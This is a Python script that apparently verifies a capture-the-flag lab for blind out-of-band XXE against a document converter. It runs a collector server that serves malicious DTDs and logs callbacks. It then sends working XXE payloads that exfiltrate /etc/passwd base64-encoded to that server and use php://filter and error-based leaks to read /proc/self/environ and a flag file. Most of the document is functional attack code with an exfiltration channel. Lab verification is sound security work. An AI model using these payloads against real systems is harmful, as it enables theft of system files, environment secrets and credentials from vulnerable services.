#!/usr/bin/env python3
"""
End-to-end verification of the DocForge blind OOB XXE lab.

Runs against a live instance. Stands up a local "attacker collector" (an HTTP
server that both serves malicious DTDs and logs out-of-band callbacks), then
exercises the three techniques:

  1. Blind reflection check  — &xxe; is NOT echoed back (confirms blind).
  2. OOB base64 exfil         — /etc/passwd exfiltrated to the callback channel.
  3. php://filter + error-based — read NUL-separated /proc/self/environ to
                                  discover FLAG_PATH, then read the multi-line flag.

Usage:  python3 verify.py [TARGET_URL] [COLLECTOR_HOST]
        TARGET defaults to http://127.0.0.1:8088
        COLLECTOR_HOST is the address the TARGET can reach us on (default 127.0.0.1)
"""
import base64
import json
import re
import sys
import threading
import time
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8088"
COLLECTOR_HOST = sys.argv[2] if len(sys.argv) > 2 else "127.0.0.1"
COLLECTOR_PORT = 9095
CONVERT = TARGET.rstrip("/") + "/api/convert.php"

callbacks = []          # logged OOB hits: (path, decoded-bytes)


class Collector(BaseHTTPRequestHandler):
    def _dtd(self, body: bytes):
        self.send_response(200)
        self.send_header("Content-Type", "application/xml-dtd")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        q = urllib.parse.parse_qs(u.query)
        base = f"http://{COLLECTOR_HOST}:{COLLECTOR_PORT}"

        if u.path == "/dtd/passwd":
            self._dtd((
                '<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">\n'
                f'<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'{base}/leak?d=%file;\'>">\n'
                '%eval;\n%exfil;\n').encode())
        elif u.path == "/dtd/environ":
            # NUL-separated file -> base64 so it survives; surfaced via error-based
            self._dtd((
                '<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/proc/self/environ">\n'
                '<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM \'file:///nonexistent/%file;\'>">\n'
                '%eval;\n%err;\n').encode())
        elif u.path == "/dtd/flag":
            path = q.get("path", ["/etc/hostname"])[0]
            # direct error-based read: multi-line content lands in the error message
            self._dtd((
                f'<!ENTITY % file SYSTEM "file://{path}">\n'
                '<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM \'file:///nonexistent/%file;\'>">\n'
                '%eval;\n%err;\n').encode())
        elif u.path == "/leak":
            d = q.get("d", [""])[0]
            try:
                dec = base64.b64decode(d)
            except Exception:
                dec = b""
            callbacks.append((self.path, dec))
            self.send_response(200); self.end_headers(); self.wfile.write(b"")
        else:
            self.send_response(404); self.end_headers()

    def log_message(self, *a):
        pass


def post_xml(xml: str) -> dict:
    req = urllib.request.Request(CONVERT, data=xml.encode(),
                                 headers={"Content-Type": "application/xml"})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return json.loads(r.read())
    except urllib.error.HTTPError as e:
        return json.loads(e.read())


def dtd_payload(path: str) -> str:
    base = f"http://{COLLECTOR_HOST}:{COLLECTOR_PORT}"
    return (f'<?xml version="1.0"?>\n'
            f'<!DOCTYPE r [ <!ENTITY % dtd SYSTEM "{base}{path}"> %dtd; ]>\n<r>x</r>')


def extract_after(warnings, marker):
    """Pull the leaked content that follows 'nonexistent/' in an error string."""
    for w in warnings:
        m = re.search(re.escape(marker) + r"(.*)", w, re.S)
        if m:
            return m.group(1)
    return None


srv = ThreadingHTTPServer(("0.0.0.0", COLLECTOR_PORT), Collector)
threading.Thread(target=srv.serve_forever, daemon=True).start()
time.sleep(0.5)

print("=" * 72)
print("1. Blind check — &xxe; file read is NOT reflected in the response")
r = post_xml('<?xml version="1.0"?><!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]><r>&xxe;</r>')
blob = json.dumps(r)
assert "status" in r and "elements" in r
assert "/root" not in blob and "bin/bash" not in blob  # no passwd leakage either
print("   response is blind (metadata only):", {k: r[k] for k in ("status", "root", "elements") if k in r})

print("=" * 72)
print("2. OOB exfil — /etc/passwd via out-of-band callback (base64)")
callbacks.clear()
post_xml(dtd_payload("/dtd/passwd"))
time.sleep(1.0)
assert callbacks, "no OOB callback received"
path, dec = callbacks[-1]
text = dec.decode("latin1")
assert "root:x:0:0" in text
print(f"   callback received: {len(dec)} bytes exfiltrated out-of-band")
print("   /etc/passwd line 1:", text.splitlines()[0])

print("=" * 72)
print("3a. php://filter + error-based — read /proc/self/environ to find FLAG_PATH")
r = post_xml(dtd_payload("/dtd/environ"))
b64 = extract_after(r.get("warnings", []), "nonexistent/")
if not b64:
    print("   !! no base64 in warnings. Raw warnings were:")
    for w in r.get("warnings", []):
        print("      -", w)
    if any("xmlLoadEntityContent input error" in w for w in r.get("warnings", [])):
        print("   HINT: the web process can't read /proc/self/environ — it dropped")
        print("         privileges (Apache/php-fpm). Run it as www-data via `php -S`")
        print("         so it stays dumpable. See docs/SOLUTION.md instructor note.")
assert b64, "no base64 environ leaked in parser errors"
b64 = re.split(r"[^A-Za-z0-9+/=]", b64.strip())[0]
environ = base64.b64decode(b64).decode("latin1")
m = re.search(r"FLAG_PATH=([^\x00]+)", environ)
assert m, "FLAG_PATH not found in environ"
flag_path = m.group(1)
print("   discovered FLAG_PATH =", flag_path)

print("=" * 72)
print("3b. Error-based — read the multi-line flag at the discovered path")
r = post_xml(dtd_payload("/dtd/flag?path=" + urllib.parse.quote(flag_path)))
leaked = extract_after(r.get("warnings", []), "nonexistent/")
assert leaked, "flag not leaked in parser errors"
# strip the trailing quote/paren noise libxml appends after the URI
leaked = leaked.split("'")[0].split('"')[0].rstrip()
print("   leaked flag file (multi-line):")
for line in leaked.splitlines():
    print("     " + line)
assert "CMC{" in leaked

print("=" * 72)
print("ALL CHECKS PASSED  — blind confirmed, /etc/passwd exfiltrated OOB,")
print("FLAG_PATH discovered via /proc/self/environ, multi-line flag read error-based.")
srv.shutdown()
